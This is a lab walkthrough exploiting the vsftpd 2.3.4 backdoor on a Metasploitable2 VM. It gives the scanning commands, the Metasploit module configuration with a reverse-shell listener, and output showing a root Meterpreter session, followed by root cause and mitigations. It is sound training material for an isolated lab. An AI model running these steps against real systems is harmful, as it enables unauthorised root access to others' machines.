# Exploiting vsftpd 2.3.4 Backdoor on Metasploitable2

A walkthrough of discovering and exploiting the well-known vsftpd 2.3.4 backdoor vulnerability on a Metasploitable2 virtual machine, using Kali Linux as the attacking machine.

> ⚠️ **Disclaimer:** This exercise was performed entirely within an isolated lab environment using [Metasploitable2](https://sourceforge.net/projects/metasploitable/), an intentionally vulnerable VM designed for security training. Never run these steps against systems you do not own or have explicit written permission to test.

## Lab Setup

| Machine | IP Address |
|---|---|
| Kali Linux (attacker) | 192.168.56.102 |
| Metasploitable2 (target) | 192.168.56.101 |

Both machines are on the same host-only virtual network (`192.168.56.0/24`).

## 1. Host Discovery

Identify live hosts on the local subnet with `arp-scan`:

```bash
sudo arp-scan -l
```

<img width="543" height="146" alt="photo_2026-12-01_12-48-12(1)" src="https://github.com/user-attachments/assets/d928a1d1-452a-4056-a01d-bec15f2c7277" />


The target machine is identified at **192.168.56.101**.

## 2. Service Enumeration

Run an `nmap` version scan against the target to enumerate open ports and running services:

```bash
nmap -sV 192.168.56.101
```

<img width="687" height="396" alt="photo_2026-12-01_12-48-09(2)" src="https://github.com/user-attachments/assets/7a6af7bd-9d21-4671-8ee2-7d17ef8c4087" />


The standout finding is **vsftpd 2.3.4** on port 21 — this version has a well-documented backdoor vulnerability.

Confirm the attacker's own network interface with `ifconfig`:

```bash
ifconfig
```

<img width="434" height="311" alt="photo_2026-12-01_12-48-05(3)" src="https://github.com/user-attachments/assets/4e2be33f-6dbf-4515-a4a9-510dad04eb8d" />


## 3. Exploitation with Metasploit

Launch the Metasploit console:

```bash
msfconsole
```

Search for a module matching the vulnerable service:

```
msf > search vsftpd
```

```
# Name                                  Disclosure Date  Rank       Check  Description
- ----                                  ---------------  ----       -----  -----------
0  exploit/unix/ftp/vsftpd_234_backdoor  2011-07-03       excellent  Yes    VSFTPD v2.3.4 Backdoor Command Execution
```

Select the module:

```
msf > use 0
msf exploit(unix/ftp/vsftpd_234_backdoor) > show options
```

### Configure the Module

Set the target host and the local host (attacker IP, used for the reverse connection):

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
msf exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST 192.168.56.102
```

Verify the final configuration:

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > show options
```

```
Name            Current Setting    Required  Description
----            ---------------    --------  -----------
RHOSTS          192.168.56.101     yes       The target host(s)
RPORT           21                 yes       The target port (TCP)
LHOST           192.168.56.102     yes       The listen address
LPORT           4444               yes       The listen port
```

### Run the Exploit

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > run
```

```
[*] Started reverse TCP handler on 192.168.56.102:4444
[*] 192.168.56.101:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (192.168.56.102:4444 -> 192.168.56.101:42172)
```

A Meterpreter session opens successfully.

## 4. Post-Exploitation

Confirm the privilege level obtained:

```
meterpreter > getuid
Server username: root
```

The backdoor grants an immediate **root** shell — no privilege escalation required.

List the root filesystem:

```
meterpreter > ls
Listing: /
```

```
Mode              Size      Last modified          Name
----              ----      -------------          ----
040755/rwxr-xr-x  4096      2012-05-13 23:35:33     bin
040755/rwxr-xr-x  4096      2012-05-13 23:36:28     boot
040755/rwxr-xr-x  4096      2026-11-10 02:16:23     etc
040755/rwxr-xr-x  4096      2010-04-16 16:16:56     home
...
040755/rwxr-xr-x  4096      2012-05-13 21:53:35     sbin
040755/rwxr-xr-x  4096      2010-03-18 18:57:38     srv
```

## Summary

| Step | Tool | Purpose |
|---|---|---|
| 1 | `arp-scan` | Discover live hosts on the network |
| 2 | `nmap -sV` | Enumerate services and identify vsftpd 2.3.4 |
| 3 | `msfconsole` | Search and configure the matching exploit module |
| 4 | `vsftpd_234_backdoor` | Exploit the backdoor to gain a root Meterpreter session |

**Root cause:** vsftpd 2.3.4 source archives distributed between June 30 and July 1, 2011 were maliciously modified to include a backdoor. Receiving a `:)` smiley in the username during FTP login triggers a listener on port 6200, granting a root shell. Metasploit's module automates the trigger and payload delivery.

**Mitigation:** Always verify checksums/signatures of downloaded software, keep services patched and updated, and never run outdated, unmaintained FTP daemons on production systems.

## References

- [Metasploitable2 Documentation](https://sourceforge.net/projects/metasploitable/)
- [Rapid7 - VSFTPD v2.3.4 Backdoor Command Execution](https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor/)
